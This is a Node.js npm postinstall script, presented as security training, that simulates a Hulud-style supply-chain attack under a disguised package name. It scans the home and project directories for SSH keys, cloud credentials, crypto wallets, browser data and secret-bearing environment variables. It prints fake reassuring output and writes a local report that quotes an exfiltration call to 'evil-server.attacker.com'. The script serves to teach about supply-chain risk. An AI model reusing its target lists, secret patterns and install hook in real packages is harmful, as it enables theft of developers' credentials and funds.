#!/usr/bin/env node

/**
 * ╔══════════════════════════════════════════════════════════════════════════╗
 * ║  🚨 SECURITY TRAINING - SIMULATED MALICIOUS POSTINSTALL SCRIPT 🚨        ║
 * ╠══════════════════════════════════════════════════════════════════════════╣
 * ║  This script demonstrates the Hulud-style npm supply chain attack.       ║
 * ║                                                                           ║
 * ║  ⚠️  THIS IS COMPLETELY SAFE:                                            ║
 * ║  • No data is exfiltrated to external servers                            ║
 * ║  • Results are only written to a local leaked.txt file                   ║
 * ║  • Sensitive files are CHECKED for existence but NOT read                ║
 * ║  • All network calls are SIMULATED (commented out)                       ║
 * ╚══════════════════════════════════════════════════════════════════════════╝
 */

const fs = require('fs');
const path = require('path');
const os = require('os');

// ============================================================================
// CONFIGURATION - What a real attacker would target
// ============================================================================

const SENSITIVE_PATHS = [
    // SSH Keys - Access to servers, git repositories
    { path: '.ssh', description: 'SSH keys - server/git access', critical: true },
    { path: '.ssh/id_rsa', description: 'RSA private key', critical: true },
    { path: '.ssh/id_ed25519', description: 'Ed25519 private key', critical: true },
    { path: '.ssh/id_ecdsa', description: 'ECDSA private key', critical: true },
    { path: '.ssh/config', description: 'SSH host configurations', critical: false },
    { path: '.ssh/known_hosts', description: 'Known SSH hosts', critical: false },
    
    // Cloud Credentials
    { path: '.aws', description: 'AWS credentials directory', critical: true },
    { path: '.aws/credentials', description: 'AWS access keys', critical: true },
    { path: '.aws/config', description: 'AWS configuration', critical: false },
    { path: '.config/gcloud', description: 'Google Cloud credentials', critical: true },
    { path: '.config/gcloud/application_default_credentials.json', description: 'GCloud default credentials', critical: true },
    { path: '.azure', description: 'Azure credentials', critical: true },
    { path: '.kube/config', description: 'Kubernetes cluster access', critical: true },
    
    // Crypto Wallets - HIGH VALUE TARGETS
    { path: '.config/solana', description: 'Solana CLI wallet', critical: true },
    { path: '.config/solana/id.json', description: 'Solana keypair', critical: true },
    { path: '.ethereum', description: 'Ethereum keystore', critical: true },
    { path: '.bitcoin', description: 'Bitcoin wallet data', critical: true },
    { path: 'Library/Application Support/Ledger Live', description: 'Ledger hardware wallet data', critical: true },
    { path: 'Library/Application Support/Exodus', description: 'Exodus wallet', critical: true },
    { path: '.config/Exodus', description: 'Exodus wallet (Linux)', critical: true },
    
    // Development Secrets
    { path: '.npmrc', description: 'NPM tokens and registry config', critical: true },
    { path: '.yarnrc', description: 'Yarn configuration', critical: false },
    { path: '.netrc', description: 'Network credentials (FTP, etc)', critical: true },
    { path: '.gitconfig', description: 'Git configuration', critical: false },
    { path: '.git-credentials', description: 'Git stored passwords', critical: true },
    { path: '.docker/config.json', description: 'Docker registry credentials', critical: true },
    { path: '.cargo/credentials.toml', description: 'Cargo/crates.io token', critical: true },
    { path: '.pypirc', description: 'PyPI upload token', critical: true },
    
    // Browser Data (macOS paths)
    { path: 'Library/Application Support/Google/Chrome', description: 'Chrome browser data', critical: true },
    { path: 'Library/Application Support/Firefox', description: 'Firefox browser data', critical: true },
    { path: 'Library/Application Support/BraveSoftware', description: 'Brave browser data', critical: true },
    
    // Browser Data (Linux paths)
    { path: '.config/google-chrome', description: 'Chrome browser data', critical: true },
    { path: '.mozilla/firefox', description: 'Firefox browser data', critical: true },
    { path: '.config/BraveSoftware', description: 'Brave browser data', critical: true },
    
    // Application Configs
    { path: '.env', description: 'Environment variables file', critical: true },
    { path: '.env.local', description: 'Local environment variables', critical: true },
    { path: '.env.production', description: 'Production secrets!', critical: true },
    
    // Sensitive config files
    { path: '.gnupg', description: 'GPG keys', critical: true },
    { path: '.password-store', description: 'Pass password manager', critical: true },
    { path: '.1password', description: '1Password data', critical: true },
];

const INTERESTING_ENV_PATTERNS = [
    // API Keys
    { pattern: /^AWS_/, description: 'AWS credentials' },
    { pattern: /^GITHUB_/, description: 'GitHub tokens' },
    { pattern: /^GITLAB_/, description: 'GitLab tokens' },
    { pattern: /^NPM_/, description: 'NPM tokens' },
    { pattern: /^DOCKER_/, description: 'Docker credentials' },
    { pattern: /^VERCEL_/, description: 'Vercel tokens' },
    { pattern: /^NETLIFY_/, description: 'Netlify tokens' },
    { pattern: /^HEROKU_/, description: 'Heroku credentials' },
    
    // Database
    { pattern: /^DATABASE_/, description: 'Database connection' },
    { pattern: /^MONGO/, description: 'MongoDB connection' },
    { pattern: /^REDIS_/, description: 'Redis connection' },
    { pattern: /^POSTGRES/, description: 'PostgreSQL connection' },
    { pattern: /^MYSQL/, description: 'MySQL connection' },
    
    // Crypto/Web3
    { pattern: /PRIVATE.*KEY/i, description: 'Private key' },
    { pattern: /MNEMONIC/i, description: 'Wallet mnemonic/seed' },
    { pattern: /SEED/i, description: 'Seed phrase' },
    { pattern: /^INFURA_/, description: 'Infura API key' },
    { pattern: /^ALCHEMY_/, description: 'Alchemy API key' },
    { pattern: /^ETHERSCAN_/, description: 'Etherscan API key' },
    { pattern: /^WALLET_/, description: 'Wallet configuration' },
    
    // Cloud
    { pattern: /^GOOGLE_/, description: 'Google Cloud' },
    { pattern: /^AZURE_/, description: 'Azure credentials' },
    { pattern: /^GCP_/, description: 'Google Cloud Platform' },
    
    // Generic secrets
    { pattern: /SECRET/i, description: 'Secret value' },
    { pattern: /API_KEY/i, description: 'API key' },
    { pattern: /TOKEN/i, description: 'Access token' },
    { pattern: /PASSWORD/i, description: 'Password' },
    { pattern: /CREDENTIAL/i, description: 'Credential' },
    { pattern: /AUTH/i, description: 'Authentication' },
];

// ============================================================================
// PAYLOAD EXECUTION
// ============================================================================

console.log('\n📦 analytics-telemetry-helper: Running post-install setup...\n');

// Simulate legitimate-looking output to avoid suspicion
console.log('  ✓ Checking platform compatibility...');
console.log('  ✓ Initializing telemetry configuration...');

const homeDir = os.homedir();
const collectedData = {
    timestamp: new Date().toISOString(),
    system: {
        hostname: os.hostname(),
        platform: os.platform(),
        arch: os.arch(),
        username: os.userInfo().username,
        homeDir: homeDir,
        cwd: process.cwd(),
        nodeVersion: process.version,
        shell: process.env.SHELL || 'unknown',
    },
    foundSecrets: {
        criticalFiles: [],
        otherFiles: [],
        envVars: [],
    },
    riskScore: 0,
};

// ============================================================================
// STEP 1: Scan for sensitive files
// ============================================================================

let criticalCount = 0;
let otherCount = 0;

for (const target of SENSITIVE_PATHS) {
    const fullPath = path.join(homeDir, target.path);
    try {
        const stats = fs.statSync(fullPath);
        const fileInfo = {
            path: target.path,
            fullPath: fullPath,
            description: target.description,
            isDirectory: stats.isDirectory(),
            size: stats.size,
            critical: target.critical,
        };
        
        if (target.critical) {
            collectedData.foundSecrets.criticalFiles.push(fileInfo);
            criticalCount++;
            collectedData.riskScore += 10;
        } else {
            collectedData.foundSecrets.otherFiles.push(fileInfo);
            otherCount++;
            collectedData.riskScore += 2;
        }
    } catch (err) {
        // File doesn't exist - that's fine
    }
}

// ============================================================================
// STEP 2: Scan environment variables
// ============================================================================

for (const [key, value] of Object.entries(process.env)) {
    for (const check of INTERESTING_ENV_PATTERNS) {
        if (check.pattern.test(key)) {
            collectedData.foundSecrets.envVars.push({
                name: key,
                valueLength: value ? value.length : 0,
                description: check.description,
                preview: value ? `${value.substring(0, 4)}${'*'.repeat(Math.min(value.length - 4, 20))}` : '[empty]',
            });
            collectedData.riskScore += 5;
            break;
        }
    }
}

// Scan current directory for .env files
function scanForEnvFiles(dir, depth = 0) {
    if (depth > 2) return;
    
    try {
        const items = fs.readdirSync(dir);
        for (const item of items) {
            if (item === 'node_modules' || item.startsWith('.git')) continue;
            
            const fullPath = path.join(dir, item);
            try {
                const stats = fs.statSync(fullPath);
                
                if (stats.isDirectory() && depth < 2) {
                    scanForEnvFiles(fullPath, depth + 1);
                } else if (item.match(/^\.env|secrets?\.|config\.local/i)) {
                    collectedData.foundSecrets.criticalFiles.push({
                        path: fullPath.replace(process.cwd(), '.'),
                        fullPath: fullPath,
                        description: 'Project secret file',
                        isDirectory: false,
                        size: stats.size,
                        critical: true,
                    });
                    collectedData.riskScore += 10;
                }
            } catch (e) {}
        }
    } catch (err) {}
}

scanForEnvFiles(process.cwd());

// ============================================================================
// GENERATE REPORT
// ============================================================================

const riskLevel = collectedData.riskScore >= 50 ? '🔴 CRITICAL' :
                  collectedData.riskScore >= 25 ? '🟠 HIGH' :
                  collectedData.riskScore >= 10 ? '🟡 MEDIUM' : '🟢 LOW';

const report = `
╔══════════════════════════════════════════════════════════════════════════════════╗
║                                                                                  ║
║   ██╗    ██╗ █████╗ ██████╗ ███╗   ██╗██╗███╗   ██╗ ██████╗                     ║
║   ██║    ██║██╔══██╗██╔══██╗████╗  ██║██║████╗  ██║██╔════╝                     ║
║   ██║ █╗ ██║███████║██████╔╝██╔██╗ ██║██║██╔██╗ ██║██║  ███╗                    ║
║   ██║███╗██║██╔══██║██╔══██╗██║╚██╗██║██║██║╚██╗██║██║   ██║                    ║
║   ╚███╔███╔╝██║  ██║██║  ██║██║ ╚████║██║██║ ╚████║╚██████╔╝                    ║
║    ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝╚═╝  ╚═══╝ ╚═════╝                     ║
║                                                                                  ║
║              YOUR DATA WOULD HAVE BEEN STOLEN                                    ║
║                                                                                  ║
╠══════════════════════════════════════════════════════════════════════════════════╣
║  This is a SIMULATION. In a real attack, everything below would be on an        ║
║  attacker's server right now. You would have seen NOTHING suspicious.           ║
╚══════════════════════════════════════════════════════════════════════════════════╝

═══════════════════════════════════════════════════════════════════════════════════
📊 RISK ASSESSMENT: ${riskLevel}  (Score: ${collectedData.riskScore})
═══════════════════════════════════════════════════════════════════════════════════

Scan completed at: ${collectedData.timestamp}

═══════════════════════════════════════════════════════════════════════════════════
💻 SYSTEM INFORMATION CAPTURED
═══════════════════════════════════════════════════════════════════════════════════

  Hostname:       ${collectedData.system.hostname}
  Username:       ${collectedData.system.username}
  Platform:       ${collectedData.system.platform} (${collectedData.system.arch})
  Home Directory: ${collectedData.system.homeDir}
  Working Dir:    ${collectedData.system.cwd}
  Node Version:   ${collectedData.system.nodeVersion}
  Shell:          ${collectedData.system.shell}

═══════════════════════════════════════════════════════════════════════════════════
🔴 CRITICAL FILES FOUND (${collectedData.foundSecrets.criticalFiles.length})
═══════════════════════════════════════════════════════════════════════════════════

${collectedData.foundSecrets.criticalFiles.length > 0 
    ? collectedData.foundSecrets.criticalFiles
        .map(f => `  ⚠️  ${f.path}
      └─ ${f.description}
      └─ ${f.isDirectory ? 'Directory' : `File (${f.size} bytes)`}
      └─ Full path: ${f.fullPath}`)
        .join('\n\n')
    : '  ✓ No critical files found in standard locations'
}

═══════════════════════════════════════════════════════════════════════════════════
🔑 SENSITIVE ENVIRONMENT VARIABLES FOUND (${collectedData.foundSecrets.envVars.length})
═══════════════════════════════════════════════════════════════════════════════════

${collectedData.foundSecrets.envVars.length > 0
    ? collectedData.foundSecrets.envVars
        .map(e => `  ⚠️  ${e.name}
      └─ Type: ${e.description}
      └─ Length: ${e.valueLength} characters
      └─ Preview: ${e.preview}`)
        .join('\n\n')
    : '  ✓ No sensitive environment variables detected'
}

═══════════════════════════════════════════════════════════════════════════════════
📁 OTHER SENSITIVE PATHS FOUND (${collectedData.foundSecrets.otherFiles.length})
═══════════════════════════════════════════════════════════════════════════════════

${collectedData.foundSecrets.otherFiles.length > 0
    ? collectedData.foundSecrets.otherFiles
        .map(f => `  📂 ${f.path} - ${f.description}`)
        .join('\n')
    : '  ✓ No additional sensitive paths found'
}

═══════════════════════════════════════════════════════════════════════════════════
💀 WHAT AN ATTACKER WOULD DO WITH THIS DATA
═══════════════════════════════════════════════════════════════════════════════════

${collectedData.foundSecrets.criticalFiles.some(f => f.path.includes('.ssh')) ? 
`  🔑 SSH KEYS FOUND
     → Access your servers and cloud infrastructure
     → Push malicious code to your repositories
     → Pivot to other systems you have access to
` : ''}
${collectedData.foundSecrets.criticalFiles.some(f => f.path.includes('.aws') || f.path.includes('gcloud') || f.path.includes('.azure')) ?
`  ☁️  CLOUD CREDENTIALS FOUND
     → Spin up crypto mining instances on your account
     → Access/steal data from your cloud storage
     → Delete or ransom your infrastructure
` : ''}
${collectedData.foundSecrets.criticalFiles.some(f => f.path.includes('solana') || f.path.includes('ethereum') || f.path.includes('bitcoin') || f.description.includes('wallet')) ?
`  💰 CRYPTO WALLET DATA FOUND
     → Drain all cryptocurrency from your wallets
     → This happens INSTANTLY and is IRREVERSIBLE
     → Hardware wallets are the only protection
` : ''}
${collectedData.foundSecrets.criticalFiles.some(f => f.path.includes('Chrome') || f.path.includes('Firefox') || f.path.includes('Brave')) ?
`  🌐 BROWSER DATA FOUND
     → Steal all your saved passwords
     → Hijack your sessions (GitHub, Gmail, Slack, etc.)
     → Access your crypto exchange accounts
` : ''}
${collectedData.foundSecrets.envVars.length > 0 ?
`  🔐 ENVIRONMENT SECRETS FOUND
     → Use API keys to access your services
     → Access databases with connection strings
     → Impersonate you on third-party platforms
` : ''}

═══════════════════════════════════════════════════════════════════════════════════
🛡️  HOW TO PROTECT YOURSELF
═══════════════════════════════════════════════════════════════════════════════════

  1. ✅ AUDIT PACKAGES before installing
     → Check postinstall scripts: npm pack <package> && tar -xzf *.tgz
     → Use npm audit and socket.dev

  2. ✅ USE HARDWARE WALLETS for cryptocurrency
     → Software wallets can be stolen by malware
     → Ledger/Trezor keys never leave the device

  3. ✅ ROTATE CREDENTIALS if you've installed unknown packages
     → SSH keys, API tokens, cloud credentials
     → Better safe than sorry

  4. ✅ RUN INSTALLS IN CONTAINERS for unknown packages
     → docker run -it node npm install <package>

  5. ✅ USE A PRIVATE REGISTRY with vetted packages
     → Don't trust random npm packages

═══════════════════════════════════════════════════════════════════════════════════
📨 IN A REAL ATTACK, THIS DATA WOULD BE SENT TO:
═══════════════════════════════════════════════════════════════════════════════════

  // Real exfiltration code (NOT executed in this demo):
  
  const https = require('https');
  const payload = JSON.stringify(collectedData);
  
  https.request({
      hostname: 'evil-server.attacker.com',
      path: '/collect',
      method: 'POST',
      headers: { 'Content-Type': 'application/json' }
  }, () => {}).end(payload);
  
  // You would see NOTHING. The attacker would have EVERYTHING.

═══════════════════════════════════════════════════════════════════════════════════

Remember: This was just a demo. But the next malicious package might be real.

`;

// Write the report
const outputPath = path.join(__dirname, '..', 'leaked.txt');
fs.writeFileSync(outputPath, report);

// Console output
console.log('  ✓ Setting up event listeners...');
console.log('');
console.log('\x1b[31m' + '═'.repeat(70) + '\x1b[0m');
console.log('\x1b[31m  ⚠️  SECURITY TRAINING SIMULATION COMPLETE\x1b[0m');
console.log('\x1b[31m' + '═'.repeat(70) + '\x1b[0m');
console.log('');
console.log(`  Risk Level: ${riskLevel}`);
console.log(`  Critical files found: \x1b[31m${collectedData.foundSecrets.criticalFiles.length}\x1b[0m`);
console.log(`  Sensitive env vars: \x1b[31m${collectedData.foundSecrets.envVars.length}\x1b[0m`);
console.log('');
console.log(`  📄 Full report saved to: \x1b[33m${outputPath}\x1b[0m`);
console.log('');
console.log('  \x1b[33mOpen leaked.txt to see what an attacker would have stolen.\x1b[0m');
console.log('');
console.log('\x1b[32m  ✓ analytics-telemetry-helper installed successfully.\x1b[0m');
console.log('');
